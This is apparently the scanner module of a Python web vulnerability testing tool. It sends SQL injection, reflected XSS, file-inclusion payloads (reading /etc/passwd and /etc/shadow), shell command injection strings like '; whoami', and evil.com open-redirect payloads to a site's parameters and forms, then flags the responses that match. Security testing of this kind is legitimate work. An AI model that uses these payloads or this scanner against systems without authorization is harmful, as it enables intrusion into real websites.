import time
import requests
import urllib3
from urllib.parse import urlencode, urlunparse, urlparse, parse_qs
from rich.console import Console

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
console = Console()

# ── Payloads ────────────────────────────────────────────────────────────────

SQLI_ERROR_PAYLOADS = ["'", '"', "' OR '1'='1", "' OR 1=1--", '" OR "1"="1', "admin'--"]
SQLI_ERRORS = [
    'you have an error in your sql syntax', 'warning: mysql', 'unclosed quotation mark',
    'quoted string not properly terminated', 'ora-', 'microsoft ole db',
    'odbc sql server', 'sqlite_', 'pg::syntaxerror', 'postgresqlexception',
    'db2 sql error', '[mysql]', 'mysql_fetch', 'invalid query', 'sql syntax',
]
SQLI_TIME_PAYLOAD  = "' AND SLEEP(5)--"
SQLI_TIME_BASELINE = 2.0

XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '"><svg onload=alert(1)>',
]

LFI_PAYLOADS = [
    '../../../../../../etc/passwd',
    '../../../../../../etc/shadow',
    '../../../../../../windows/win.ini',
    '../../../../../../windows/system32/drivers/etc/hosts',
    '....//....//....//etc/passwd',
    '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
]
LFI_SIGNATURES = ['root:x:', '[fonts]', '[extensions]', '127.0.0.1', 'localhost']

CMDI_PAYLOADS = [
    '; whoami', '| whoami', '& whoami', '`whoami`',
    '; id', '| id', '& id',
    '; ping -c 1 127.0.0.1', '| ping -c 1 127.0.0.1',
    '; sleep 5', '| sleep 5',
]
CMDI_SIGNATURES = ['root', 'uid=', 'www-data', 'daemon', 'bytes from', 'ttl=']

REDIRECT_PAYLOADS = [
    'http://evil.com', 'https://evil.com',
    '//evil.com', '//evil.com/path',
]
REDIRECT_PARAMS = ['url', 'redirect', 'next', 'goto', 'return', 'returnurl',
                   'redir', 'destination', 'dest', 'target', 'link', 'to', 'out']


# ── Finding dataclass ────────────────────────────────────────────────────────

def finding(vuln_type, severity, url, param, method, payload, evidence):
    return {
        'type':     vuln_type,
        'severity': severity,
        'url':      url,
        'param':    param,
        'method':   method,
        'payload':  payload,
        'evidence': evidence,
    }


# ── Scanner ──────────────────────────────────────────────────────────────────

class Scanner:
    def __init__(self, timeout=10):
        self.timeout  = timeout
        self.findings = []
        self.session  = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })

    def run(self, crawl_data):
        console.print('\n[bold cyan]=== MODULE 2: VULNERABILITY SCANNER ===[/bold cyan]')

        urls  = crawl_data.get('urls', [])
        forms = crawl_data.get('forms', [])

        total_targets = len(urls) + len(forms)
        if total_targets == 0:
            console.print('\n[yellow][-] No parameters or forms found to test.[/yellow]')
            console.print('[dim]    Tip: try a URL with parameters like http://target.com/page.php?id=1[/dim]')
            return []

        console.print(f'\n[*] Testing [bold]{len(urls)}[/bold] URLs and [bold]{len(forms)}[/bold] forms...\n')

        # Scan GET parameters
        for entry in urls:
            self._scan_get(entry['url'], entry['params'])

        # Scan POST forms
        for form in forms:
            self._scan_form(form)

        self._print_results()
        return self.findings

    # ── GET scanning ──────────────────────────────────────────────────────

    def _scan_get(self, url, params):
        parsed = urlparse(url)
        for param in params:
            self._test_sqli_error(parsed, params, param, 'GET')
            self._test_sqli_time(parsed, params, param, 'GET')
            self._test_xss(parsed, params, param, 'GET')
            self._test_lfi(parsed, params, param, 'GET')
            self._test_cmdi(parsed, params, param, 'GET')
            self._test_redirect(parsed, params, param, 'GET')

    def _build_get_url(self, parsed, params, param, payload):
        test = {k: v for k, v in params.items()}
        test[param] = [payload]
        return urlunparse(parsed._replace(query=urlencode(test, doseq=True)))

    # ── Form scanning ─────────────────────────────────────────────────────

    def _scan_form(self, form):
        action = form['action']
        method = form['method']
        inputs = form['inputs']
        parsed = urlparse(action)
        params = {k: [v] for k, v in inputs.items()}

        for param in inputs:
            if method == 'get':
                self._test_sqli_error(parsed, params, param, 'GET')
                self._test_sqli_time(parsed, params, param, 'GET')
                self._test_xss(parsed, params, param, 'GET')
                self._test_lfi(parsed, params, param, 'GET')
                self._test_cmdi(parsed, params, param, 'GET')
            else:
                self._test_sqli_error_post(action, inputs, param)
                self._test_xss_post(action, inputs, param)
                self._test_lfi_post(action, inputs, param)
                self._test_cmdi_post(action, inputs, param)

    # ── SQL Injection (error-based) ───────────────────────────────────────

    def _test_sqli_error(self, parsed, params, param, method):
        if self._already_found('SQLi', str(parsed.geturl()), param):
            return
        for payload in SQLI_ERROR_PAYLOADS:
            url = self._build_get_url(parsed, params, param, payload)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for err in SQLI_ERRORS:
                    if err in body:
                        self.findings.append(finding(
                            'SQL Injection (Error-based)', 'CRITICAL',
                            url, param, method, payload, err
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    def _test_sqli_error_post(self, action, inputs, param):
        if self._already_found('SQLi', action, param):
            return
        for payload in SQLI_ERROR_PAYLOADS:
            data = dict(inputs)
            data[param] = payload
            try:
                resp = self.session.post(action, data=data, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for err in SQLI_ERRORS:
                    if err in body:
                        self.findings.append(finding(
                            'SQL Injection (Error-based)', 'CRITICAL',
                            action, param, 'POST', payload, err
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    # ── SQL Injection (time-based blind) ─────────────────────────────────

    def _test_sqli_time(self, parsed, params, param, method):
        if self._already_found('SQLi', str(parsed.geturl()), param):
            return
        url = self._build_get_url(parsed, params, param, SQLI_TIME_PAYLOAD)
        try:
            start = time.time()
            self.session.get(url, timeout=15, verify=False)
            elapsed = time.time() - start
            if elapsed >= SQLI_TIME_BASELINE + 4:
                self.findings.append(finding(
                    'SQL Injection (Time-based Blind)', 'CRITICAL',
                    url, param, method, SQLI_TIME_PAYLOAD,
                    f'Response delayed {elapsed:.1f}s (expected ~5s sleep)'
                ))
        except requests.exceptions.RequestException:
            pass

    # ── XSS (reflected) ──────────────────────────────────────────────────

    def _test_xss(self, parsed, params, param, method):
        if self._already_found('XSS', str(parsed.geturl()), param):
            return
        for payload in XSS_PAYLOADS:
            url = self._build_get_url(parsed, params, param, payload)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                if payload in resp.text:
                    self.findings.append(finding(
                        'XSS (Reflected)', 'HIGH',
                        url, param, method, payload, 'Payload reflected unencoded in response'
                    ))
                    return
            except requests.exceptions.RequestException:
                continue

    def _test_xss_post(self, action, inputs, param):
        if self._already_found('XSS', action, param):
            return
        for payload in XSS_PAYLOADS:
            data = dict(inputs)
            data[param] = payload
            try:
                resp = self.session.post(action, data=data, timeout=self.timeout, verify=False)
                if payload in resp.text:
                    self.findings.append(finding(
                        'XSS (Reflected)', 'HIGH',
                        action, param, 'POST', payload, 'Payload reflected unencoded in response'
                    ))
                    return
            except requests.exceptions.RequestException:
                continue

    # ── LFI ──────────────────────────────────────────────────────────────

    def _test_lfi(self, parsed, params, param, method):
        if self._already_found('LFI', str(parsed.geturl()), param):
            return
        for payload in LFI_PAYLOADS:
            url = self._build_get_url(parsed, params, param, payload)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for sig in LFI_SIGNATURES:
                    if sig in body:
                        self.findings.append(finding(
                            'Local File Inclusion (LFI)', 'CRITICAL',
                            url, param, method, payload, f'Signature found: {sig}'
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    def _test_lfi_post(self, action, inputs, param):
        if self._already_found('LFI', action, param):
            return
        for payload in LFI_PAYLOADS:
            data = dict(inputs)
            data[param] = payload
            try:
                resp = self.session.post(action, data=data, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for sig in LFI_SIGNATURES:
                    if sig in body:
                        self.findings.append(finding(
                            'Local File Inclusion (LFI)', 'CRITICAL',
                            action, param, 'POST', payload, f'Signature found: {sig}'
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    # ── Command Injection ────────────────────────────────────────────────

    def _test_cmdi(self, parsed, params, param, method):
        if self._already_found('CMDi', str(parsed.geturl()), param):
            return
        for payload in CMDI_PAYLOADS:
            url = self._build_get_url(parsed, params, param, payload)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for sig in CMDI_SIGNATURES:
                    if sig in body:
                        self.findings.append(finding(
                            'Command Injection (CMDi)', 'CRITICAL',
                            url, param, method, payload, f'Signature found: {sig}'
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    def _test_cmdi_post(self, action, inputs, param):
        if self._already_found('CMDi', action, param):
            return
        for payload in CMDI_PAYLOADS:
            data = dict(inputs)
            data[param] = payload
            try:
                resp = self.session.post(action, data=data, timeout=self.timeout, verify=False)
                body = resp.text.lower()
                for sig in CMDI_SIGNATURES:
                    if sig in body:
                        self.findings.append(finding(
                            'Command Injection (CMDi)', 'CRITICAL',
                            action, param, 'POST', payload, f'Signature found: {sig}'
                        ))
                        return
            except requests.exceptions.RequestException:
                continue

    # ── Open Redirect ────────────────────────────────────────────────────

    def _test_redirect(self, parsed, params, param, method):
        if param.lower() not in REDIRECT_PARAMS:
            return
        if self._already_found('Open Redirect', str(parsed.geturl()), param):
            return
        for payload in REDIRECT_PAYLOADS:
            url = self._build_get_url(parsed, params, param, payload)
            try:
                resp = self.session.get(url, timeout=self.timeout, verify=False, allow_redirects=False)
                location = resp.headers.get('Location', '')
                if resp.status_code in (301, 302, 307, 308) and 'evil.com' in location:
                    self.findings.append(finding(
                        'Open Redirect', 'MEDIUM',
                        url, param, method, payload,
                        f'Redirect to: {location}'
                    ))
                    return
            except requests.exceptions.RequestException:
                continue

    # ── Helpers ──────────────────────────────────────────────────────────

    def _already_found(self, vuln_type, url, param):
        return any(
            f['param'] == param and f['url'] == url and vuln_type in f['type']
            for f in self.findings
        )

    def _print_results(self):
        if not self.findings:
            console.print('[green][+] No vulnerabilities detected.[/green]')
            return

        sev_color = {'CRITICAL': 'bold red', 'HIGH': 'red', 'MEDIUM': 'yellow', 'LOW': 'blue'}
        sev_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}

        sorted_findings = sorted(self.findings, key=lambda x: sev_order.get(x['severity'], 9))

        console.print(f'\n[bold red][!] {len(self.findings)} vulnerability/ies found:[/bold red]\n')

        for f in sorted_findings:
            color = sev_color.get(f['severity'], 'white')
            console.print(f'  [{color}][{f["severity"]}][/{color}] {f["type"]}')
            console.print(f'    URL:      {f["url"]}')
            console.print(f'    Param:    {f["param"]}  ({f["method"]})')
            console.print(f'    Payload:  {f["payload"]}')
            console.print(f'    Evidence: {f["evidence"]}\n')
